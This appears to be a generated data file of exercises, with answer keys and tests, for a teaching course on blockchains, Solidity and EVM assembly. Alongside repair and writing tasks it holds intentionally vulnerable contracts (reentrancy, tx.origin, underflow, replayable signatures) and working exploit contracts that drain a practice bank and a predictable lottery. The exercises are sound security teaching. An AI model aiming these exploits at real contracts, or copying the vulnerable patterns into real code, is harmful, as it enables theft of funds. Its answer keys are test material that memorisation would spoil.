// Made by build.mjs from content/
export const GROUPS = [["Blocks and payments","You write what happens to the chain. Some exercises ask you to cheat."],["Networks and attacks","Settings of a network. Your answer is run, often many times."],["Repair the contract","Each contract loses money or lets the wrong person in. A few words are enough."],["Write a contract","Your contract plays the same story as a correct one."],["Be the attacker, to understand it","Only against the practice contracts on this page. Whoever has done it once will not write such a contract."],["Machine code of the EVM","Stack, memory and storage by hand."]];
export const TASKS = [
 {
  "id": "t-pay",
  "kind": "chain",
  "group": "Blocks and payments",
  "name": "Change comes back",
  "task": "Add a block in which Asha pays 12 to Bela and 8 to the shop. At the end the shop must have 8, Bela 62 and Asha 30.",
  "hint": "Begin with  block by Bela,  then one payment in each line. The reward of 50 goes to the miner.",
  "start": "difficulty 10\nblock by Asha\n",
  "answer": "difficulty 10\nblock by Asha\nblock by Bela\nAsha -> Bela 12\nAsha -> Shop 8\n",
  "goal": {
   "valid": true,
   "bal": {
    "Asha": 30,
    "Bela": 62,
    "Shop": 8
   }
  }
 },
 {
  "id": "t-fee",
  "kind": "chain",
  "group": "Blocks and payments",
  "name": "Who gets the fee?",
  "task": "Chirag should mine the third block and end up with exactly 53. Nobody pays him directly.",
  "hint": "The fees of all payments in a block go to its miner, on top of the reward.",
  "start": "difficulty 10\nblock by Asha\nblock by Bela\nblock by Chirag\n",
  "answer": "difficulty 10\nblock by Asha\nblock by Bela\nblock by Chirag\nAsha -> Shop 10 fee 1\nBela -> Shop 10 fee 2\n",
  "goal": {
   "valid": true,
   "bal": {
    "Chirag": 53
   },
   "blocks": 3
  }
 },
 {
  "id": "t-cert",
  "kind": "chain",
  "group": "Blocks and payments",
  "name": "A forged certificate",
  "task": "Be the cheater: in block 1 the note must say \"Mallory 9.9\", and all checks must be fine again. Leave the first four lines as they are.",
  "hint": "After the change the hash of block 1 is different. So block 2 no longer fits, and so on. How many blocks must be mined again?",
  "start": "difficulty 11\nblock by Asha\nnote \"Mallory 5.1\"\nblock by Bela\nblock by Chirag\n",
  "answer": "difficulty 11\nblock by Asha\nnote \"Mallory 5.1\"\nblock by Bela\nblock by Chirag\nchange 1.1 to note \"Mallory 9.9\"\nmine again 1-3\n",
  "goal": {
   "valid": true,
   "note": [
    1,
    "Mallory 9.9"
   ],
   "head": 4
  }
 },
 {
  "id": "t-double",
  "kind": "chain",
  "group": "Blocks and payments",
  "name": "The rejected block",
  "task": "The network refuses this chain. Repair it by changing one line, so that the shop gets its 30 and Chirag his 15.",
  "hint": "Asha has two outputs, one from each of her blocks. \"again\" takes one that was already spent.",
  "start": "difficulty 10\nblock by Asha\nblock by Asha\nblock by Bela\nAsha -> Shop 30\nagain Asha -> Chirag 15\n",
  "answer": "difficulty 10\nblock by Asha\nblock by Asha\nblock by Bela\nAsha -> Shop 30\nAsha -> Chirag 15\n",
  "goal": {
   "valid": true,
   "bal": {
    "Shop": 30,
    "Chirag": 15,
    "Asha": 55
   }
  }
 },
 {
  "id": "t-caught",
  "kind": "chain",
  "group": "Blocks and payments",
  "name": "Caught by the signature only",
  "task": "Change the payment in block 2 so that Mallory gets the 20. Do all the work again. At the end only one kind of check may fail: the signature. Leave the first five lines as they are.",
  "hint": "change 2.1 to …, and then mine again from block 2 to the end.",
  "start": "difficulty 10\nblock by Asha\nblock by Bela\nAsha -> Shop 20\nblock by Bela\n",
  "answer": "difficulty 10\nblock by Asha\nblock by Bela\nAsha -> Shop 20\nblock by Bela\nchange 2.1 to Asha -> Mallory 20\nmine again 2-3\n",
  "goal": {
   "only": "signature",
   "head": 5
  }
 },
 {
  "id": "t-stale",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "Fewer lost blocks",
  "task": "The news needs 10 seconds. Choose the time between two blocks so that less than 5 % of the blocks are thrown away, but not more than 200 seconds. Change only that line.",
  "hint": "Lost share ≈ delay · (1 − 1/4) / block time.",
  "start": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 10\nblock every 20\nrun 20000\n",
  "answer": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 10\nblock every 190\nrun 20000\n",
  "goal": {
   "stale": 0.05,
   "max": 200,
   "fixed": {
    "delay": 10,
    "n": 4
   }
  }
 },
 {
  "id": "t-wait",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "A patient shop",
  "task": "Mallory has 20 % of the power. How many confirmations must the shop wait for, so that she succeeds with less than 1 %? Take the smallest number.",
  "hint": "Use the calculator for double spending, column \"Exact\".",
  "start": "kind pow\nAsha 50\nBela 30\nMallory 20\ndelay 1\nblock every 60\nrun 9000\ndouble spend by Mallory after 1\n",
  "answer": "kind pow\nAsha 50\nBela 30\nMallory 20\ndelay 1\nblock every 60\nrun 9000\ndouble spend by Mallory after 8\n",
  "goal": {
   "risk": 0.01,
   "q": 0.2
  }
 },
 {
  "id": "t-liars",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "Two liars",
  "task": "Mallory and Eve both lie. Add honest nodes, but as few as possible, so that the honest ones always agree and always finish.",
  "hint": "n ≥ 3f + 1.",
  "start": "kind pbft\nMallory lying\nEve lying\nBela\nChirag\nrequests 1\ndelay 2\nrun 2000\n",
  "answer": "kind pbft\nMallory lying\nEve lying\nBela\nChirag\nDivya\nFarid\nGita\nrequests 1\ndelay 2\nrun 2000\n",
  "goal": {
   "liars": 2,
   "n": 7
  }
 },
 {
  "id": "t-break",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "Break the agreement",
  "task": "Four nodes stand one liar. Change as little as possible, so that two honest nodes decide for different things.",
  "hint": "One more liar is enough. The leader is the first node.",
  "start": "kind pbft\nMallory lying\nBela\nChirag\nDivya\nrequests 1\ndelay 2\nrun 2000\n",
  "answer": "kind pbft\nMallory lying\nBela\nChirag\nDivya lying\nrequests 1\ndelay 2\nrun 2000\n",
  "goal": {
   "split": true,
   "n": 4,
   "bad": 2
  }
 },
 {
  "id": "t-stop",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "Alive, but not final",
  "task": "All four hold 25 % of the stake. Let the chain grow, but no checkpoint may become final. Nobody lies, and the cable stays whole.",
  "hint": "More than two thirds of the stake must vote. Somebody could be offline.",
  "start": "kind pos\nAsha 25\nBela 25\nChirag 25\nDivya 25\nslot 12\nrun 600\n",
  "answer": "kind pos\nAsha 25\nBela 25\nChirag 25 offline\nDivya 25 offline\nslot 12\nrun 600\n",
  "goal": {
   "nofinal": true
  }
 },
 {
  "id": "t-selfish",
  "kind": "net",
  "group": "Networks and attacks",
  "name": "From when does it pay?",
  "task": "Give Mallory a whole number of percent, as small as possible, so that selfish mining brings her more than her share. The four others share the rest, and nobody hears her blocks first.",
  "hint": "The limit is (1 − γ) / (3 − 2γ) with γ = 0.",
  "start": "kind pow\nAsha\nBela\nChirag\nDivya\nMallory 20 selfish\ndelay 0.01\nblock every 60\nrun 12000\n",
  "answer": "kind pow\nAsha\nBela\nChirag\nDivya\nMallory 34 selfish\ndelay 0.01\nblock every 60\nrun 12000\n",
  "goal": {
   "selfish": 34
  }
 },
 {
  "id": "f-reenter",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "The bank that pays twice",
  "task": "The thief empties this bank. Change the order of the lines in withdraw, so that everybody gets only their own money.",
  "hint": "First set the balance to 0, then send.",
  "start": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n        balance[msg.sender] = 0;\n    }\n}\n",
  "answer": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        balance[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy Bank\nBela: Bank.deposit() value 5\nBela: Bank.withdraw()\nBela: Bank.withdraw()\nBela: Bank.balance(Bela)",
   "Asha: deploy Bank\nBela: Bank.deposit() value 5\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1\nBela: Bank.withdraw()"
  ],
  "extra": "contract Thief {\n    Bank bank;\n    constructor(Bank b) { bank = b; }\n    function attack() public payable { bank.deposit{value: msg.value}(); bank.withdraw(); }\n    receive() external payable { if (address(bank).balance >= 1 ether) bank.withdraw(); }\n}\n"
 },
 {
  "id": "f-origin",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "The wrong question",
  "task": "The game can empty the wallet of Asha as soon as she plays. One word in pay is wrong.",
  "hint": "tx.origin is the person at the very beginning. Who calls directly?",
  "start": "contract Wallet {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function pay(address payable to, uint value) public {\n        require(tx.origin == owner, \"Not the owner\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "answer": "contract Wallet {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function pay(address payable to, uint value) public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy Wallet value 10\nAsha: Wallet.pay(Bela, 1 ether)\nBela: Wallet.pay(Bela, 1 ether)",
   "Asha: deploy Wallet value 10\nMallory: deploy Game(Wallet)\nAsha: Game.play()"
  ],
  "extra": "contract Game {\n    Wallet wallet; address payable boss = payable(msg.sender);\n    constructor(Wallet w) { wallet = w; }\n    function play() public { wallet.pay(boss, address(wallet).balance); }\n}\n"
 },
 {
  "id": "f-owner",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "Anybody can take the money",
  "task": "Only the one who deployed the box may open it. Everybody may put something in.",
  "hint": "Remember msg.sender in the constructor and compare it with require.",
  "start": "contract Box {\n    function put() public payable { }\n\n    function open() public {\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n",
  "answer": "contract Box {\n    address owner;\n    constructor() { owner = msg.sender; }\n\n    function put() public payable { }\n\n    function open() public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy Box\nBela: Box.put() value 4\nMallory: Box.open()\nAsha: Box.open()"
  ],
  "extra": ""
 },
 {
  "id": "f-vote",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "Vote as often as you like",
  "task": "Everybody may vote once. Now one person can decide the whole election.",
  "hint": "A mapping(address => bool) remembers who has voted.",
  "start": "contract Vote {\n    uint[3] public votes;\n\n    function vote(uint i) public {\n        votes[i]++;\n    }\n}\n",
  "answer": "contract Vote {\n    uint[3] public votes;\n    mapping(address => bool) done;\n\n    function vote(uint i) public {\n        require(!done[msg.sender], \"Only once\");\n        done[msg.sender] = true;\n        votes[i]++;\n    }\n}\n",
  "tests": [
   "Asha: deploy Vote\nAsha: Vote.vote(1)\nMallory: Vote.vote(2)\nMallory: Vote.vote(2)\nBela: Vote.vote(1)\nBela: Vote.votes(1)\nBela: Vote.votes(2)"
  ],
  "extra": ""
 },
 {
  "id": "f-overflow",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "Rich by subtraction",
  "task": "Mallory owns nothing and can still send. Repair the condition. The unchecked block may stay or go.",
  "hint": "balance − value ≥ 0 is always true for uint. Compare the two numbers directly.",
  "start": "contract Token {\n    mapping(address => uint) public balanceOf;\n    constructor() { balanceOf[msg.sender] = 1000; }\n\n    function transfer(address to, uint value) public {\n        unchecked {\n            require(balanceOf[msg.sender] - value >= 0, \"Not enough\");\n            balanceOf[msg.sender] -= value;\n            balanceOf[to] += value;\n        }\n    }\n}\n",
  "answer": "contract Token {\n    mapping(address => uint) public balanceOf;\n    constructor() { balanceOf[msg.sender] = 1000; }\n\n    function transfer(address to, uint value) public {\n        require(balanceOf[msg.sender] >= value, \"Not enough\");\n        balanceOf[msg.sender] -= value;\n        balanceOf[to] += value;\n    }\n}\n",
  "tests": [
   "Asha: deploy Token\nAsha: Token.transfer(Bela, 300)\nMallory: Token.transfer(Bela, 1)\nBela: Token.transfer(Asha, 301)\nBela: Token.transfer(Asha, 300)\nAsha: Token.balanceOf(Asha)\nAsha: Token.balanceOf(Mallory)"
  ],
  "extra": ""
 },
 {
  "id": "f-replay",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "A cheque works only once",
  "task": "A signed cheque can be cashed again and again. Make every cheque usable only once.",
  "hint": "Remember the hash of each cheque that was paid: mapping(bytes32 => bool).",
  "start": "contract Cheque {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function cash(address payable to, uint value, uint number, uint8 v, bytes32 r, bytes32 s) public {\n        bytes32 h = keccak256(abi.encodePacked(to, value, number));\n        require(ecrecover(h, v, r, s) == owner, \"Wrong signature\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "answer": "contract Cheque {\n    address owner = msg.sender;\n    mapping(bytes32 => bool) used;\n    constructor() payable { }\n\n    function cash(address payable to, uint value, uint number, uint8 v, bytes32 r, bytes32 s) public {\n        bytes32 h = keccak256(abi.encodePacked(to, value, number));\n        require(!used[h], \"Already paid\");\n        require(ecrecover(h, v, r, s) == owner, \"Wrong signature\");\n        used[h] = true;\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy Cheque value 10\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\nBela: Cheque.cash(Bela, 2 ether, 1, sign(Asha, Bela, 2 ether, 1))\nBela: Cheque.cash(Bela, 2 ether, 2, sign(Asha, Bela, 2 ether, 2))\nMallory: Cheque.cash(Mallory, 2 ether, 3, sign(Mallory, Mallory, 2 ether, 3))"
  ],
  "extra": ""
 },
 {
  "id": "f-gas",
  "kind": "sol",
  "group": "Repair the contract",
  "name": "Too expensive",
  "task": "sum(n) adds 1 + 2 + … + n to total. For n = 50 it may cost at most 40,000 gas (without the first use). The result must stay the same.",
  "hint": "Writing into the storage is expensive. Do it once.",
  "start": "contract Adder {\n    uint public total = 1;\n\n    function sum(uint n) public {\n        for (uint i = 1; i <= n; i++) total += i;\n    }\n}\n",
  "answer": "contract Adder {\n    uint public total = 1;\n\n    function sum(uint n) public {\n        total += n * (n + 1) / 2;\n    }\n}\n",
  "tests": [
   "Asha: deploy Adder\nAsha: Adder.sum(50)\nAsha: Adder.sum(0)\nAsha: Adder.sum(7)\nAsha: Adder.total()"
  ],
  "extra": "",
  "gas": [
   1,
   40000
  ]
 },
 {
  "id": "w-register",
  "kind": "sol",
  "group": "Write a contract",
  "name": "Marks that only the teacher can enter",
  "task": "Write set(address student, uint marks) for the one who deployed the contract only, with at most 100 marks. The mapping marks is public.",
  "hint": "Two require lines and one assignment.",
  "start": "contract Marks {\n    mapping(address => uint) public marks;\n\n    function set(address student, uint m) public {\n    }\n}\n",
  "answer": "contract Marks {\n    mapping(address => uint) public marks;\n    address teacher = msg.sender;\n\n    function set(address student, uint m) public {\n        require(msg.sender == teacher, \"Only the teacher\");\n        require(m <= 100, \"At most 100\");\n        marks[student] = m;\n    }\n}\n",
  "tests": [
   "Asha: deploy Marks\nAsha: Marks.set(Bela, 72)\nBela: Marks.set(Bela, 99)\nAsha: Marks.set(Chirag, 101)\nBela: Marks.marks(Bela)\nBela: Marks.marks(Chirag)"
  ],
  "extra": ""
 },
 {
  "id": "w-token",
  "kind": "sol",
  "group": "Write a contract",
  "name": "Your own token",
  "task": "Write transfer. It fails if the sender has too little. Otherwise the amount goes from one to the other, and the event Transfer is sent.",
  "hint": "Since version 0.8 the subtraction fails by itself, but require with a text is friendlier.",
  "start": "contract Token {\n    mapping(address => uint) public balanceOf;\n    event Transfer(address indexed from, address indexed to, uint value);\n\n    constructor(uint n) { balanceOf[msg.sender] = n; }\n\n    function transfer(address to, uint value) public returns (bool) {\n        return true;\n    }\n}\n",
  "answer": "contract Token {\n    mapping(address => uint) public balanceOf;\n    event Transfer(address indexed from, address indexed to, uint value);\n\n    constructor(uint n) { balanceOf[msg.sender] = n; }\n\n    function transfer(address to, uint value) public returns (bool) {\n        require(balanceOf[msg.sender] >= value, \"Not enough\");\n        balanceOf[msg.sender] -= value;\n        balanceOf[to] += value;\n        emit Transfer(msg.sender, to, value);\n        return true;\n    }\n}\n",
  "tests": [
   "Asha: deploy Token(100)\nAsha: Token.transfer(Bela, 30)\nBela: Token.transfer(Chirag, 31)\nBela: Token.transfer(Chirag, 30)\nBela: Token.balanceOf(Bela)\nBela: Token.balanceOf(Chirag)\nBela: Token.balanceOf(Asha)",
   "Asha: deploy Token(5)\nAsha: Token.transfer(Asha, 5)\nAsha: Token.balanceOf(Asha)"
  ],
  "extra": "",
  "events": true
 },
 {
  "id": "w-lock",
  "kind": "sol",
  "group": "Write a contract",
  "name": "Money for later",
  "task": "put() keeps the money of the sender. take() gives it back, but not before one hour has passed since the last put().",
  "hint": "block.timestamp + 1 hours. Set the amount to 0 before you send.",
  "start": "contract Later {\n    mapping(address => uint) public amount;\n\n    function put() public payable {\n        amount[msg.sender] += msg.value;\n    }\n\n    function take() public {\n    }\n}\n",
  "answer": "contract Later {\n    mapping(address => uint) public amount;\n    mapping(address => uint) free;\n\n    function put() public payable {\n        amount[msg.sender] += msg.value;\n        free[msg.sender] = block.timestamp + 1 hours;\n    }\n\n    function take() public {\n        require(block.timestamp >= free[msg.sender], \"Too early\");\n        uint x = amount[msg.sender];\n        amount[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy Later\nBela: Later.put() value 3\nBela: Later.take()\ntime +1 hours\nBela: Later.take()\nBela: Later.amount(Bela)",
   "Asha: deploy Later\nBela: Later.put() value 3\ntime +50 minutes\nBela: Later.put() value 1\ntime +20 minutes\nBela: Later.take()\nChirag: Later.put() value 2\ntime +2 hours\nBela: Later.take()"
  ],
  "extra": ""
 },
 {
  "id": "w-king",
  "kind": "sol",
  "group": "Write a contract",
  "name": "The old king fetches his money",
  "task": "A stubborn king can block this game. Do not send in claim. Write the amount into owed instead, and let everybody fetch it with withdraw().",
  "hint": "owed[king] += price; and in withdraw the usual three steps.",
  "start": "contract King {\n    address public king; uint public price;\n    mapping(address => uint) public owed;\n\n    function claim() public payable {\n        require(msg.value > price, \"Too low\");\n        if (king != address(0)) {\n            (bool ok, ) = king.call{value: price}(\"\");\n            require(ok);\n        }\n        king = msg.sender;\n        price = msg.value;\n    }\n\n    function withdraw() public {\n    }\n}\n",
  "answer": "contract King {\n    address public king; uint public price;\n    mapping(address => uint) public owed;\n\n    function claim() public payable {\n        require(msg.value > price, \"Too low\");\n        if (king != address(0)) owed[king] += price;\n        king = msg.sender;\n        price = msg.value;\n    }\n\n    function withdraw() public {\n        uint x = owed[msg.sender];\n        owed[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "tests": [
   "Asha: deploy King\nBela: King.claim() value 1\nChirag: King.claim() value 2\nBela: King.owed(Bela)\nBela: King.withdraw()\nBela: King.owed(Bela)",
   "Asha: deploy King\nMallory: deploy Stubborn\nMallory: Stubborn.claim(King) value 2\nChirag: King.claim() value 3\nAsha: King.king()"
  ],
  "extra": "contract Stubborn { function claim(King k) public payable { k.claim{value: msg.value}(); } }\n"
 },
 {
  "id": "r-thief",
  "kind": "sol",
  "group": "Be the attacker, to understand it",
  "name": "Write the thief",
  "task": "Below your contract stands the careless bank from the chapter on reentrancy, with 8 ether inside. Write Thief so that attack() with 1 ether empties it. It is a practice bank inside of this page.",
  "hint": "Deposit, withdraw, and when money arrives in receive(), withdraw again as long as the bank has something.",
  "start": "contract Thief {\n    Bank bank;\n    constructor(Bank b) { bank = b; }\n\n    function attack() public payable {\n        bank.deposit{value: msg.value}();\n        bank.withdraw();\n    }\n\n    receive() external payable { }\n}\n",
  "answer": "contract Thief {\n    Bank bank;\n    constructor(Bank b) { bank = b; }\n\n    function attack() public payable {\n        bank.deposit{value: msg.value}();\n        bank.withdraw();\n    }\n\n    receive() external payable {\n        if (address(bank).balance >= 1 ether) bank.withdraw();\n    }\n}\n",
  "tests": [
   "Asha: deploy Bank\nBela: Bank.deposit() value 5\nChirag: Bank.deposit() value 3\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1"
  ],
  "extra": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n        balance[msg.sender] = 0;\n    }\n}\n",
  "end": {
   "Bank": "0"
  }
 },
 {
  "id": "r-lottery",
  "kind": "sol",
  "group": "Be the attacker, to understand it",
  "name": "A lottery that can be calculated",
  "task": "Write win(), which plays with 1 ether and always wins. The lottery takes its \"random\" number from the time and the block number.",
  "hint": "In the same transaction your contract sees the same block.timestamp and block.number. Without receive() your contract can't take the prize.",
  "start": "contract Player {\n    function win(Lottery l) public payable {\n        l.play{value: 1 ether}(7);\n    }\n\n    receive() external payable { }\n}\n",
  "answer": "contract Player {\n    function win(Lottery l) public payable {\n        uint n = uint(keccak256(abi.encodePacked(block.timestamp, block.number))) % 100;\n        l.play{value: 1 ether}(n);\n    }\n\n    receive() external payable { }\n}\n",
  "tests": [
   "Asha: deploy Lottery value 30\nMallory: deploy Player\nMallory: Player.win(Lottery) value 1"
  ],
  "extra": "contract Lottery {\n    constructor() payable { }\n    function play(uint guess) public payable {\n        require(msg.value == 1 ether, \"1 ether\");\n        if (guess == uint(keccak256(abi.encodePacked(block.timestamp, block.number))) % 100) {\n            (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n            require(ok);\n        }\n    }\n}\n",
  "end": {
   "Lottery": "0"
  }
 },
 {
  "id": "m-square",
  "kind": "asm",
  "group": "Machine code of the EVM",
  "name": "Square of the input",
  "task": "Give back x · x. The input x stands in the first 32 bytes.",
  "hint": "PUSH 0, CALLDATALOAD brings x onto the stack. DUP1 copies it.",
  "start": "PUSH 0\nCALLDATALOAD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "answer": "PUSH 0\nCALLDATALOAD\nDUP1\nMUL\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "tests": [
   [
    3
   ],
   [
    0
   ],
   [
    12
   ],
   [
    1000
   ]
  ]
 },
 {
  "id": "m-max",
  "kind": "asm",
  "group": "Machine code of the EVM",
  "name": "The larger of two",
  "task": "Two numbers come in, x at byte 0 and y at byte 32. Give back the larger one.",
  "hint": "JUMPI jumps if the second value of the stack is not 0. LT compares the top with the one below.",
  "start": "PUSH 0\nCALLDATALOAD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "answer": "      PUSH 0\n      CALLDATALOAD   // x\n      PUSH 32\n      CALLDATALOAD   // x y\n      DUP2\n      DUP2           // x y x y\n      LT             // y < x ?\n      JUMPI first\n      SWAP1          // y x\nfirst: POP            // the larger one is left\n      PUSH 0\n      MSTORE\n      PUSH 32\n      PUSH 0\n      RETURN\n",
  "tests": [
   [
    3,
    8
   ],
   [
    8,
    3
   ],
   [
    5,
    5
   ],
   [
    0,
    1
   ]
  ]
 },
 {
  "id": "m-fact",
  "kind": "asm",
  "group": "Machine code of the EVM",
  "name": "Factorial",
  "task": "Give back n!. For 0 the result is 1.",
  "hint": "Keep the product and the counter on the stack and jump back while the counter is not 0.",
  "start": "PUSH 0\nCALLDATALOAD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "answer": "      PUSH 1         // p\n      PUSH 0\n      CALLDATALOAD   // p n\nloop: DUP1\n      ISZERO\n      JUMPI end\n      DUP1           // p n n\n      SWAP2          // n n p\n      MUL            // n p\n      SWAP1          // p n\n      PUSH 1\n      SWAP1\n      SUB            // p n-1\n      JUMP loop\nend:  POP\n      PUSH 0\n      MSTORE\n      PUSH 32\n      PUSH 0\n      RETURN\n",
  "tests": [
   [
    0
   ],
   [
    1
   ],
   [
    5
   ],
   [
    10
   ]
  ]
 },
 {
  "id": "m-count",
  "kind": "asm",
  "group": "Machine code of the EVM",
  "name": "A counter that stays",
  "task": "Every call adds 1 to the number in storage 0 and gives back the new value. The tests call three times.",
  "hint": "SLOAD, ADD, DUP1, SSTORE.",
  "start": "PUSH 1\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "answer": "PUSH 0\nSLOAD\nPUSH 1\nADD\nDUP1\nPUSH 0\nSSTORE\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "tests": [
   [],
   [],
   []
  ]
 },
 {
  "id": "m-cheap",
  "kind": "asm",
  "group": "Machine code of the EVM",
  "name": "Even or odd, very cheap",
  "task": "Give back 1 for an even input and 0 for an odd one. At most 60 gas for the execution.",
  "hint": "The last bit decides. AND with 1, then ISZERO.",
  "start": "PUSH 0\nCALLDATALOAD\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "answer": "PUSH 1\nPUSH 0\nCALLDATALOAD\nAND\nISZERO\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "tests": [
   [
    4
   ],
   [
    7
   ],
   [
    0
   ],
   [
    1
   ]
  ],
  "gas": 60
 }
];
